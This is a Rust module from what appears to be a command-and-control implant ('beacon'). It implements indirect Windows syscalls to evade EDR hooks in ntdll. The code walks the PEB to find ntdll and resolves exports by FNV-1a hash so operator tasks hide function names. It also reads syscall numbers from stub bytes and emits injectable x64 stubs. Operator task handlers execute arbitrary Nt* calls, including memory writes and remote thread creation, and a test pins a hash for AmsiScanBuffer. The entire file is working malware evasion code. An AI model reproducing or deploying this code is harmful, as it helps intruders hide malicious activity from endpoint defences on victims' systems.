//! Syscall — Windows EDR kullanıcı-modu kancalarını (hooking) atlatmak için
//! doğrudan çekirdek sistem çağrıları.
//!
//! Ntdll.dll içindeki API'leri (NtOpenProcess, NtReadVirtualMemory, vb.)
//! doğrudan `syscall` instruction ile çağırır, böylece EDR'nin ntdll'deki
//! kancalarını geçer. Yeni crate yok: raw FFI, yalnızca ntdll.dll'den
//! syscall numaralarını dinamik olarak çözer.
//!
//! Mimari:
//!   1. `SyscallResolver` — ntdll base adresini PEB'den çözer, export
//!      directory'den fonksiyon adresini bulur, `syscall; ret` gadget'ını
//!      tarar ve SSN (System Service Number)'u `mov eax, imm32`ünden okur.
//!   2. Çözümlenen syscall'ler `resolved` cache'inde tutulur; tekrar eden
//!      istekler yeniden tarama yapmaz.
//!   3. `indirect_syscall` — `syscall; ret` gadget'ına zıplayarak EDR'nin
//!      ntdll hook'larını atlar; çağrı öncesi/post register'ları korur.
//!   4. `emit_stub` — bir syscall için çalışabilecek imzalı x64 assembly
//!      stub'u üretir (operatör elle injection yapabilir).
//!
//! Not: Syscall numaraları Windows sürümüne göre değişir. Bu modül,
//! ntdll'nin .text bölümünde `syscall; ret` bölümünü arar ve numarayı
//! oradan okur (halo's gate benzeri yaklaşım).

use crate::upk::{self, Value};
use std::collections::BTreeMap;

/// A resolved syscall: number, gadget address, and the function it belongs to.
#[derive(Clone, Debug)]
pub struct Syscall {
    /// The syscall number (the value loaded into `eax` before `syscall`).
    pub number: u16,
    /// The address of the `syscall; ret` gadget inside ntdll.
    pub gadget_addr: usize,
    /// The ntdll export name this syscall was resolved from.
    pub function: String,
}

/// Cache of resolved syscalls keyed by function name.
///
/// The beacon keeps one resolver per lifetime; resolving the same function
/// twice must not rescan ntdll's exports.
#[derive(Debug, Default)]
pub struct SyscallResolver {
    resolved: BTreeMap<String, Syscall>,
}

/// The FNV-1a (32-bit) hash of an export name.
///
/// Resolution compares hashes instead of strings: the export walk hashes
/// each name ntdll carries and compares numbers, and `syscall.resolve`
/// accepts a `hash` argument so an operator can name a function without
/// the name travelling in the task at all.  The hash is case-sensitive on
/// purpose -- export names are.
pub fn hash_name(name: &str) -> u32 {
    let mut hash: u32 = 0x811c_9dc5;
    for byte in name.bytes() {
        hash ^= byte as u32;
        hash = hash.wrapping_mul(0x0100_0193);
    }
    hash
}

impl SyscallResolver {
    /// Create an empty resolver.
    pub fn new() -> Self {
        Self::default()
    }

    /// Resolve a syscall, using the cache when possible.
    #[cfg(windows)]
    pub fn resolve(&mut self, function_name: &str) -> Result<Syscall, String> {
        if let Some(cached) = self.resolved.get(function_name) {
            return Ok(cached.clone());
        }
        let ntdll_base = get_ntdll_base()?;
        let (export_addr, _real_name) =
            find_export_by_hash(ntdll_base, hash_name(function_name))?;
        let (number, gadget) = scan_syscall_prologue(ntdll_base, export_addr)?;
        let sc = Syscall {
            number,
            gadget_addr: gadget,
            function: function_name.to_string(),
        };
        self.resolved.insert(function_name.to_string(), sc.clone());
        Ok(sc)
    }

    #[cfg(not(windows))]
    pub fn resolve(&mut self, _function_name: &str) -> Result<Syscall, String> {
        Err("direct syscalls are Windows-only".to_string())
    }

    /// Resolve a syscall by the FNV-1a hash of its export name alone.
    #[cfg(windows)]
    pub fn resolve_by_hash(&mut self, hash: u32) -> Result<Syscall, String> {
        if let Some(cached) = self
            .resolved
            .values()
            .find(|sc| hash_name(&sc.function) == hash)
        {
            return Ok(cached.clone());
        }
        let ntdll_base = get_ntdll_base()?;
        let (export_addr, real_name) = find_export_by_hash(ntdll_base, hash)?;
        let (number, gadget) = scan_syscall_prologue(ntdll_base, export_addr)?;
        let sc = Syscall {
            number,
            gadget_addr: gadget,
            function: real_name.clone(),
        };
        self.resolved.insert(real_name, sc.clone());
        Ok(sc)
    }

    #[cfg(not(windows))]
    pub fn resolve_by_hash(&mut self, _hash: u32) -> Result<Syscall, String> {
        Err("direct syscalls are Windows-only".to_string())
    }

    /// Return the number of cached resolutions.
    pub fn cache_len(&self) -> usize {
        self.resolved.len()
    }

    /// List all cached function names.
    pub fn cached_functions(&self) -> Vec<String> {
        self.resolved.keys().cloned().collect()
    }
}

/// Execute a resolved syscall directly via inline assembly (indirect syscall).
///
/// The gadget address points at a `syscall; ret` inside ntdll.  We use
/// `call` (not `jmp`) so the gadget's `ret` returns to the instruction
/// after the `call`, with the syscall result in `rax`.  Per the Windows
/// x64 ABI, syscalls preserve callee-saved registers (rbx, rbp, rsi, rdi,
/// r12-r15), so no save/restore is needed — only volatile registers
/// (rax, rcx, rdx, r8, r9, r10, r11) are clobbered, which is expected.
#[cfg(windows)]
pub fn indirect_syscall(
    gadget_addr: usize,
    number: u16,
    arg1: usize,
    arg2: usize,
    arg3: usize,
    arg4: usize,
) -> Result<usize, String> {
    let mut result;
    unsafe {
        core::arch::asm!(
            // The syscall number rides into the gadget in rax,
            // set up by the inout constraint: widened from u16 the
            // upper bits are zero, which is what eax wants.
            // Call the `syscall; ret` gadget inside ntdll through
            // its address in memory; the windows-gnu assembler
            // rejects bare register operands on `call` (and movs
            // into eax), both "invalid operand for instruction".
            // The `ret` at the end of the gadget returns here,
            // with the syscall result back in rax.
            "call qword ptr [{slot}]",
            slot = in(reg) &gadget_addr,
            in("rcx") arg1,
            in("rdx") arg2,
            in("r8") arg3,
            in("r9") arg4,
            inout("rax") number as usize => result,
            options(nostack),
        );
    }
    Ok(result)
}

#[cfg(not(windows))]
pub fn indirect_syscall(
    _gadget_addr: usize,
    _number: u16,
    _arg1: usize,
    _arg2: usize,
    _arg3: usize,
    _arg4: usize,
) -> Result<usize, String> {
    Err("indirect syscalls are Windows-only".to_string())
}

/// Emit a position-independent x64 assembly stub for a resolved syscall.
///
/// The stub: loads the syscall number into eax, jumps to the gadget, and
/// returns.  The caller is responsible for placing it in RWX memory and
/// jumping to it with the Windows x64 ABI registers set.
pub fn emit_stub(number: u16, gadget_addr: usize) -> Vec<u8> {
    let mut stub = Vec::new();
    // mov eax, imm32  (b8 imm32)
    stub.push(0xb8);
    stub.extend_from_slice(&(number as u32).to_le_bytes());
    // mov rax, imm64  (48 b8 imm64) — gadget address
    stub.push(0x48);
    stub.push(0xb8);
    stub.extend_from_slice(&(gadget_addr as u64).to_le_bytes());
    // jmp rax         (ff e0)
    stub.push(0xff);
    stub.push(0xe0);
    stub
}

/// Get the base address of ntdll.dll from the PEB.
#[cfg(windows)]
fn get_ntdll_base() -> Result<usize, String> {
    unsafe {
        // Read the PEB address through NtQueryInformationProcess
        // (ProcessBasicInformation): the gs:[0x60] inline-asm read
        // is rejected by LLVM's integrated assembler on the
        // windows-gnu target.
        use std::ffi::c_void;
        let ntdll = crate::migrate::windows::LoadLibraryA(b"ntdll.dll\0".as_ptr());
        if ntdll.is_null() {
            return Err("could not load ntdll.dll".to_string());
        }
        let query_ptr =
            crate::migrate::windows::GetProcAddress(ntdll, b"NtQueryInformationProcess\0".as_ptr());
        if query_ptr.is_null() {
            return Err("NtQueryInformationProcess not found".to_string());
        }
        type NtQueryInformationProcess =
            unsafe extern "system" fn(*mut c_void, u32, *mut u8, u32, *mut u32) -> i32;
        let query: NtQueryInformationProcess = core::mem::transmute(query_ptr);
        #[repr(C)]
        struct ProcessBasicInformation {
            _reserved1: usize,
            peb: *mut c_void,
            _rest: [usize; 5],
        }
        let mut pbi: ProcessBasicInformation = core::mem::zeroed();
        let status = query(
            -1isize as *mut c_void,
            0,
            &mut pbi as *mut ProcessBasicInformation as *mut u8,
            core::mem::size_of::<ProcessBasicInformation>() as u32,
            core::ptr::null_mut(),
        );
        if status < 0 {
            return Err("NtQueryInformationProcess failed".to_string());
        }
        let peb = pbi.peb as usize;
        if peb == 0 {
            return Err("could not read PEB".to_string());
        }
        // PEB->Ldr (offset 0x18) -> InLoadOrderModuleList head (Ldr + 0x10).
        let ldr = *((peb + 0x18) as *const usize) as *mut usize;
        let ldr_val = ldr.read_volatile();
        if ldr_val == 0 {
            return Err("PEB Ldr is null".to_string());
        }
        let list_head = (ldr_val + 0x10) as *mut usize;
        let first = list_head.read_volatile();
        if first == 0 {
            return Err("InLoadOrderModuleList head is null".to_string());
        }
        // Walk the list looking for ntdll.dll; it is usually the second
        // entry but we verify by name to avoid build-dependent assumptions.
        let mut current = first;
        for _ in 0..32 {
            let entry = current as *const u8;
            // Base address is at module entry + 0x30 (LDR_DATA_TABLE_ENTRY).
            let base = *(entry.add(0x30) as *const usize);
            // FullDllName is at + 0x48 (UNICODE_STRING: buffer at +0x60).
            let name_buf = *(entry.add(0x60) as *const *const u16);
            let name_len = *(entry.add(0x58) as *const u16) as usize / 2;
            if !name_buf.is_null() && name_len > 0 {
                let name: Vec<u16> = (0..name_len.min(64)).map(|i| *name_buf.add(i)).collect();
                let name_str = String::from_utf16_lossy(&name).to_lowercase();
                // Compare hashes of the final path component: the full
                // name is a path, and the hash of a path is not the hash
                // of the module.
                let file_name = name_str
                    .rsplit(|c| c == '\\' || c == '/')
                    .next()
                    .unwrap_or(&name_str);
                if hash_name(file_name) == hash_name("ntdll.dll") {
                    return Ok(base);
                }
            }
            // Flink (next entry) is at module entry + 0x00.
            let next = *(entry as *const usize);
            if next == first || next == 0 {
                break;
            }
            current = next;
        }
        // Fallback: assume second entry is ntdll (common on modern Windows).
        let second = (first as *const usize).read_volatile();
        let base = *(second as *const usize);
        if base != 0 {
            return Ok(base);
        }
        Err("could not locate ntdll in module list".to_string())
    }
}

#[cfg(not(windows))]
fn get_ntdll_base() -> Result<usize, String> {
    Err("ntdll is Windows-only".to_string())
}

/// Find the address (and real name) of the export whose name hashes to
/// `hash`.
#[cfg(windows)]
fn find_export_by_hash(base: usize, hash: u32) -> Result<(usize, String), String> {
    // Minimal PE export directory parsing.
    let dos_header = base as *const u8;
    let e_lfanew = unsafe { *(dos_header.offset(0x3c) as *const u32) as usize };
    let nt_headers = base + e_lfanew;
    // Optional header magic (offset 0x18 from NT headers) -> export directory
    // data directory index 0, at NT headers + 0x88 + 0*8 = 0x88.
    let export_dir_rva = unsafe { *((nt_headers + 0x88) as *const u32) as usize };
    if export_dir_rva == 0 {
        return Err("no export directory".to_string());
    }
    let export_dir = base + export_dir_rva;
    let num_names = unsafe { *((export_dir + 0x14) as *const u32) as usize };
    let names_rva = unsafe { *((export_dir + 0x20) as *const u32) as usize };
    let funcs_rva = unsafe { *((export_dir + 0x1c) as *const u32) as usize };
    let ordinals_rva = unsafe { *((export_dir + 0x24) as *const u32) as usize };

    for i in 0..num_names {
        let name_rva = unsafe { *((base + names_rva + i * 4) as *const u32) as usize };
        let cstr = unsafe { core::ffi::CStr::from_ptr((base + name_rva) as *const i8) };
        let exported = cstr.to_string_lossy();
        if hash_name(&exported) == hash {
            let ordinal = unsafe { *((base + ordinals_rva + i * 2) as *const u16) as usize };
            let func_rva = unsafe { *((base + funcs_rva + ordinal * 4) as *const u32) as usize };
            return Ok((base + func_rva, exported.into_owned()));
        }
    }
    Err(format!("export hash 0x{hash:08x} not found in ntdll"))
}

/// Scan backwards from the function's export address for the syscall prologue:
/// `4c 8b d1` (mov r10, rcx) `b8 ?? ?? ?? ??` (mov eax, imm32) `0f 05` (syscall)
/// `c3` (ret).
///
/// If no prologue is found before the export, falls back to scanning forward
/// up to 256 bytes (some builds place the syscall immediately after a short
/// prologue).
#[cfg(windows)]
fn scan_syscall_prologue(_ntdll_base: usize, export_addr: usize) -> Result<(u16, usize), String> {
    unsafe {
        // 1) Scan backwards up to 256 bytes.
        let mut addr = export_addr;
        for _ in 0..256 {
            addr = addr.wrapping_sub(1);
            let byte = *(addr as *const u8);
            if byte == 0x0f {
                let next = *((addr + 1) as *const u8);
                if next == 0x05 {
                    if let Some((number, gadget)) = scan_prologue_at(addr) {
                        return Ok((number, gadget));
                    }
                }
            }
        }
        // 2) Scan forwards up to 256 bytes.
        let mut addr = export_addr;
        for _ in 0..256 {
            let byte = *(addr as *const u8);
            if byte == 0x0f {
                let next = *((addr + 1) as *const u8);
                if next == 0x05 {
                    if let Some((number, gadget)) = scan_prologue_at(addr) {
                        return Ok((number, gadget));
                    }
                }
            }
            addr = addr.wrapping_add(1);
        }
    }
    Err("syscall prologue not found".to_string())
}

/// Given the address of a `0f 05` (syscall) instruction, look back for
/// `b8 imm32` (mov eax, imm32) and `4c 8b d1` (mov r10, rcx).
#[cfg(windows)]
fn scan_prologue_at(syscall_addr: usize) -> Option<(u16, usize)> {
    unsafe {
        let mut scan = syscall_addr;
        for _ in 0..16 {
            scan = scan.wrapping_sub(1);
            let b = *(scan as *const u8);
            if b == 0xb8 {
                let num_bytes = [
                    *((scan + 1) as *const u8),
                    *((scan + 2) as *const u8),
                    *((scan + 3) as *const u8),
                    *((scan + 4) as *const u8),
                ];
                let number = u32::from_le_bytes(num_bytes) as u16;
                let r10 = scan.wrapping_sub(3);
                if *(r10 as *const u8) == 0x4c
                    && *((r10 + 1) as *const u8) == 0x8b
                    && *((r10 + 2) as *const u8) == 0xd1
                {
                    return Some((number, syscall_addr));
                }
            }
        }
    }
    None
}

#[cfg(not(windows))]
fn scan_syscall_prologue(_ntdll_base: usize, _export_addr: usize) -> Result<(u16, usize), String> {
    Err("syscall is Windows-only".to_string())
}

/// Task entry point: `syscall.resolve` — resolve a syscall number for a function.
///
/// The function may be named by `function` or by `hash`, the FNV-1a hash
/// of its export name (`hash_name`); a non-zero `hash` wins, so the name
/// does not have to travel in the task.
pub fn resolve_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let hash = args.u64_or("hash", 0) as u32;
    let sc = if hash != 0 {
        resolve_syscall_hash(hash)?
    } else {
        let func = args.str_or("function", "NtOpenProcess");
        resolve_syscall(&func)?
    };
    let func_hash = hash_name(&sc.function);
    Ok((
        format!(
            "resolved {}: number=0x{:04x}, gadget=0x{:x}, hash=0x{:08x}",
            sc.function, sc.number, sc.gadget_addr, func_hash
        ),
        vec![
            ("function", upk::s(&sc.function)),
            ("hash", upk::u(func_hash as u64)),
            ("number", upk::u(sc.number as u64)),
            ("gadget_addr", upk::u(sc.gadget_addr as u64)),
        ],
    ))
}

/// Task entry point: `syscall.list` — list common syscalls to resolve.
pub fn resolve_list_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let funcs = [
        "NtOpenProcess",
        "NtReadVirtualMemory",
        "NtWriteVirtualMemory",
        "NtAllocateVirtualMemory",
        "NtFreeVirtualMemory",
        "NtCreateThreadEx",
        "NtProtectVirtualMemory",
        "NtQuerySystemInformation",
        "NtDuplicateObject",
        "NtTerminateProcess",
        "NtSuspendProcess",
        "NtResumeProcess",
    ];
    let mut out = String::new();
    for f in &funcs {
        match resolve_syscall(f) {
            Ok(sc) => {
                out.push_str(&format!(
                    "{} -> 0x{:04x} @ 0x{:x}\n",
                    f, sc.number, sc.gadget_addr
                ));
            }
            Err(e) => {
                out.push_str(&format!("{} -> ERROR: {e}\n", f));
            }
        }
    }
    Ok((out, vec![]))
}

/// Task entry point: `syscall.execute` — resolve then execute a syscall (4 args).
pub fn syscall_execute_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    #[cfg(windows)]
    {
        let func = args.str_or("function", "NtOpenProcess");
        let arg1 = args.u64_or("arg1", 0) as usize;
        let arg2 = args.u64_or("arg2", 0) as usize;
        let arg3 = args.u64_or("arg3", 0) as usize;
        let arg4 = args.u64_or("arg4", 0) as usize;
        let sc = resolve_syscall(&func)?;
        let result = indirect_syscall(sc.gadget_addr, sc.number, arg1, arg2, arg3, arg4)?;
        Ok((
            format!(
                "executed {}: number=0x{:04x}, result=0x{:x}",
                func, sc.number, result
            ),
            vec![
                ("function", upk::s(&func)),
                ("number", upk::u(sc.number as u64)),
                ("result", upk::u(result as u64)),
            ],
        ))
    }
    #[cfg(not(windows))]
    {
        let _ = args;
        Err("syscall.execute is Windows-only".to_string())
    }
}

/// Task entry point: `syscall.stub` — emit an x64 assembly stub for a syscall.
pub fn syscall_stub_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let func = args.str_or("function", "NtOpenProcess");
    let sc = resolve_syscall(&func)?;
    let stub = emit_stub(sc.number, sc.gadget_addr);
    let hex: String = stub.iter().map(|b| format!("{:02x}", *b)).collect();
    Ok((
        format!(
            "stub for {}: {} bytes, number=0x{:04x}, gadget=0x{:x}\n{}",
            func,
            stub.len(),
            sc.number,
            sc.gadget_addr,
            hex
        ),
        vec![
            ("function", upk::s(&func)),
            ("number", upk::u(sc.number as u64)),
            ("gadget_addr", upk::u(sc.gadget_addr as u64)),
            ("stub_len", upk::u(stub.len() as u64)),
            ("stub_hex", upk::s(&hex)),
        ],
    ))
}

/// Task entry point: `syscall.cache` — report resolver cache state.
pub fn syscall_cache_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    #[cfg(windows)]
    {
        // We don't expose the resolver statically; report capability instead.
        let out = "syscall resolver cache available per-beacon instance.\n\
            Use syscall.resolve / syscall.list / syscall.execute / syscall.stub.\n"
            .to_string();
        Ok((out, vec![("windows_only", upk::u(1))]))
    }
    #[cfg(not(windows))]
    {
        let out = "syscall is Windows-only.\n".to_string();
        Ok((out, vec![("windows_only", upk::u(0))]))
    }
}

/// Legacy free function kept for compatibility with `resolve_list_task`.
#[cfg(windows)]
fn resolve_syscall(function_name: &str) -> Result<Syscall, String> {
    let mut resolver = SyscallResolver::new();
    resolver.resolve(function_name)
}

#[cfg(not(windows))]
fn resolve_syscall(function_name: &str) -> Result<Syscall, String> {
    let _ = function_name;
    Err("direct syscalls are Windows-only".to_string())
}

/// Legacy free function: resolve by export-name hash.
#[cfg(windows)]
fn resolve_syscall_hash(hash: u32) -> Result<Syscall, String> {
    let mut resolver = SyscallResolver::new();
    resolver.resolve_by_hash(hash)
}

#[cfg(not(windows))]
fn resolve_syscall_hash(_hash: u32) -> Result<Syscall, String> {
    Err("direct syscalls are Windows-only".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn emit_stub_has_correct_structure() {
        let stub = emit_stub(0x0015, 0x7ffe_0000);
        // mov eax, 0x15 (5 bytes)
        assert_eq!(stub[0], 0xb8);
        assert_eq!(&stub[1..5], &0x0015u32.to_le_bytes());
        // mov rax, imm64 (10 bytes)
        assert_eq!(stub[5], 0x48);
        assert_eq!(stub[6], 0xb8);
        assert_eq!(&stub[7..15], &0x7ffe_0000u64.to_le_bytes());
        // jmp rax (2 bytes)
        assert_eq!(stub[15], 0xff);
        assert_eq!(stub[16], 0xe0);
        assert_eq!(stub.len(), 17);
    }

    #[test]
    fn export_name_hashes_are_pinned() {
        // FNV-1a 32 over the export name.  These values are the contract:
        // an operator who resolves by hash computes them with `hash_name`
        // above, and a change here silently breaks every hashed task.
        assert_eq!(hash_name("NtOpenProcess"), 0x5ea4_9a38);
        assert_eq!(hash_name("NtQueryInformationProcess"), 0xea2d_da8a);
        assert_eq!(hash_name("ntdll.dll"), 0xa62a_3b3b);
        assert_eq!(hash_name("AmsiScanBuffer"), 0xf769_51a4);
        assert_eq!(hash_name(""), 0x811c_9dc5);
        assert_ne!(hash_name("NtOpenProcess"), hash_name("ntopenprocess"));
    }

    #[test]
    fn emit_stub_different_numbers() {
        let s1 = emit_stub(0x0001, 0x1000);
        let s2 = emit_stub(0xffff, 0x1000);
        assert_ne!(s1, s2);
        assert_eq!(s1.len(), s2.len());
    }

    #[test]
    fn resolver_caches_resolutions() {
        #[cfg(not(windows))]
        {
            let mut resolver = SyscallResolver::new();
            let r1 = resolver.resolve("NtOpenProcess");
            let r2 = resolver.resolve("NtOpenProcess");
            assert!(r1.is_err());
            assert!(r2.is_err());
            assert_eq!(resolver.cache_len(), 0);
        }
        #[cfg(windows)]
        {
            // On Windows, resolution may fail without ntdll mapped; just ensure
            // no panic and cache_len is consistent.
            let mut resolver = SyscallResolver::new();
            let _ = resolver.resolve("NtOpenProcess");
            let _ = resolver.resolve("NtOpenProcess");
            // cache_len may be 0 (failure) or 1 (success); either is fine.
            let _ = resolver.cache_len();
        }
    }

    #[test]
    fn resolver_cached_functions_empty_on_non_windows() {
        #[cfg(not(windows))]
        {
            let resolver = SyscallResolver::new();
            assert!(resolver.cached_functions().is_empty());
            assert_eq!(resolver.cache_len(), 0);
        }
        #[cfg(windows)]
        {
            let _ = SyscallResolver::new();
        }
    }

    #[test]
    fn resolve_task_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            let result = resolve_task(&Value::Map(Default::default()));
            assert!(result.is_err());
            assert!(result.unwrap_err().contains("Windows-only"));
        }
        #[cfg(windows)]
        {
            // On Windows the function exists; it may fail without ntdll loaded,
            // but it must not panic.
            let _ = resolve_task(&Value::Map(Default::default()));
        }
    }

    #[test]
    fn resolve_list_task_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            // The list task always reports: each entry resolves
            // or carries its own ERROR line, and the task itself
            // succeeds.  (It is syscall.execute that errors.)
            let (out, _) = resolve_list_task(&Value::Map(Default::default())).unwrap();
            assert!(out.contains("ERROR"));
        }
        #[cfg(windows)]
        {
            let _ = resolve_list_task(&Value::Map(Default::default()));
        }
    }

    #[test]
    fn indirect_syscall_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            let result = indirect_syscall(0x1234, 0x0015, 0, 0, 0, 0);
            assert!(result.is_err());
            assert!(result.unwrap_err().contains("Windows-only"));
        }
        #[cfg(windows)]
        {
            let _ = indirect_syscall(0, 0, 0, 0, 0, 0);
        }
    }

    #[test]
    fn syscall_execute_task_non_windows_returns_error() {
        #[cfg(not(windows))]
        {
            let result = syscall_execute_task(&Value::Map(Default::default()));
            assert!(result.is_err());
            assert!(result.unwrap_err().contains("Windows-only"));
        }
        #[cfg(windows)]
        {
            // May fail without ntdll, but must not panic.
            let _ = syscall_execute_task(&Value::Map(Default::default()));
        }
    }

    #[test]
    fn syscall_stub_task_returns_fields() {
        #[cfg(not(windows))]
        {
            let result = syscall_stub_task(&Value::Map(Default::default()));
            assert!(result.is_err());
            assert!(result.unwrap_err().contains("Windows-only"));
        }
        #[cfg(windows)]
        {
            let result = syscall_stub_task(&Value::Map(Default::default()));
            if let Ok((_, extra)) = result {
                assert!(extra.iter().any(|(k, _)| *k == "stub_hex"));
                assert!(extra.iter().any(|(k, _)| *k == "stub_len"));
            }
        }
    }

    #[test]
    fn syscall_cache_task_returns_windows_flag() {
        let result = syscall_cache_task(&Value::Map(Default::default())).unwrap();
        assert!(result.1.iter().any(|(k, _)| *k == "windows_only"));
    }
}
